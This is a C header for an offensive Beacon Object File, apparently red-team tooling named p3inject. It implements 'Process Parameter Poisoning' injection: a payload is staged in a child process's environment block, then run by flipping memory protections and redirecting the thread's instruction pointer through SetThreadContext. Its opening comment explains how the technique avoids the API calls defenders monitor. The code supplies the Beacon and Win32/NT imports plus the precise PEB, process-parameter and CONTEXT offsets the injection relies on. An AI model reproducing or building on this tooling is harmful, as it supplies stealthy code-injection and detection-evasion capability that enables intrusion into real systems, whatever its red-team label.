/* bofdefs.h — p3inject: Process Parameter Poisoning (P³) execution BOF.
 *
 * Adopts the best-practice tradecraft of Orange-Cyberdefense/p3-loader: stage a
 * payload inside a freshly-created child process's PROCESS PARAMETERS (the
 * environment block copied verbatim by the kernel during CreateProcessW), then
 * redirect execution — WITHOUT VirtualAllocEx, WITHOUT WriteProcessMemory,
 * WITHOUT CreateRemoteThread, and WITHOUT a suspended process / SuspendThread.
 * The kernel performs the cross-process write; the operator only reads the child
 * PEB to locate the bytes, flips them executable (VirtualProtectEx) and points
 * the child's initial thread at them (Get/SetThreadContext).
 *
 * Windows-x64 only. AUTHORIZED RED-TEAM USE ONLY. Detection + rest-gaps: README.md.
 */
#ifndef RACCOON_P3INJECT_BOFDEFS_H
#define RACCOON_P3INJECT_BOFDEFS_H

#ifdef _WIN32
#  define BEACON_IMPORT __declspec(dllimport)
#  define WINBOF_IMPORT __declspec(dllimport)
#else
#  define BEACON_IMPORT
#  define WINBOF_IMPORT
#endif

typedef unsigned long long u64;
typedef unsigned int       u32;
typedef unsigned short     u16;
typedef unsigned char      u8;

/* ---- Beacon API (subset) ------------------------------------------------- */
typedef struct {
    char *original;
    char *buffer;
    int   length;
    int   size;
} datap;

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR  0x0d

BEACON_IMPORT void  BeaconDataParse(datap *parser, char *buffer, int size);
BEACON_IMPORT char *BeaconDataExtract(datap *parser, int *size);
BEACON_IMPORT void  BeaconPrintf(int type, const char *fmt, ...);

/* ---- Win32 / NT types + imports (resolved as MODULE$Func by the loader) --- */
typedef void  *PVOID;
typedef void  *HANDLE;
typedef int    BOOL;
typedef long   NTSTATUS;
typedef unsigned long DWORD;
typedef unsigned short WCHAR;

/* STARTUPINFOW is opaque here: we zero a byte buffer and set cb (first DWORD).
 * PROCESS_INFORMATION layout is stable and small — declared explicitly. */
typedef struct {
    HANDLE hProcess;
    HANDLE hThread;
    DWORD  dwProcessId;
    DWORD  dwThreadId;
} PROCESS_INFORMATION;

/* Creation flags / protections. */
#define MEM_COMMIT_RESERVE      0x3000
#define PAGE_READWRITE          0x04
#define PAGE_EXECUTE_READWRITE  0x40
#define CREATE_NO_WINDOW        0x08000000  /* keep the sacrificial child headless */

/* NtQueryInformationProcess: ProcessBasicInformation class == 0. We read into a
 * 48-byte PROCESS_BASIC_INFORMATION; PebBaseAddress sits at offset 0x08. */
#define ProcessBasicInformation 0

/* x64 CONTEXT is accessed via a raw, 16-byte-aligned buffer + documented byte
 * offsets (winnt.h): ContextFlags @0x30, Rip @0xF8. CONTEXT_CONTROL selects the
 * control registers only (segment/flags/rsp/rip) — enough to redirect Rip.
 * CONTEXT_AMD64 (0x00100000) | CONTEXT_CONTROL (0x1). */
#define CTX_SIZE            1256
#define CTX_OFF_FLAGS       0x30
#define CTX_OFF_RIP         0xF8
#define CONTEXT_CONTROL_X64 0x00100001

/* RTL_USER_PROCESS_PARAMETERS field offsets in the child (x64):
 *   PEB->ProcessParameters   @ PEB+0x20
 *   ProcessParameters->Environment @ +0x80 (PVOID to the env block) */
#define PEB_OFF_PROCESSPARAMS 0x20
#define RUPP_OFF_ENVIRONMENT  0x80

WINBOF_IMPORT BOOL  KERNEL32$CreateProcessW(WCHAR *appName, WCHAR *cmdLine, PVOID pa, PVOID ta,
                                            BOOL inherit, DWORD flags, PVOID env, WCHAR *curDir,
                                            PVOID si, PROCESS_INFORMATION *pi);
WINBOF_IMPORT PVOID KERNEL32$VirtualAlloc(PVOID addr, u64 size, DWORD type, DWORD protect);
WINBOF_IMPORT BOOL  KERNEL32$ReadProcessMemory(HANDLE h, PVOID base, PVOID buf, u64 size, u64 *read);
WINBOF_IMPORT BOOL  KERNEL32$VirtualProtectEx(HANDLE h, PVOID addr, u64 size, DWORD np, DWORD *old);
WINBOF_IMPORT BOOL  KERNEL32$GetThreadContext(HANDLE thr, PVOID ctx);
WINBOF_IMPORT BOOL  KERNEL32$SetThreadContext(HANDLE thr, PVOID ctx);
WINBOF_IMPORT BOOL  KERNEL32$TerminateProcess(HANDLE h, u32 code);
WINBOF_IMPORT BOOL  KERNEL32$CloseHandle(HANDLE h);
WINBOF_IMPORT DWORD KERNEL32$GetLastError(void);
WINBOF_IMPORT NTSTATUS NTDLL$NtQueryInformationProcess(HANDLE h, u32 cls, PVOID buf, u32 len, u32 *retlen);

#endif /* RACCOON_P3INJECT_BOFDEFS_H */
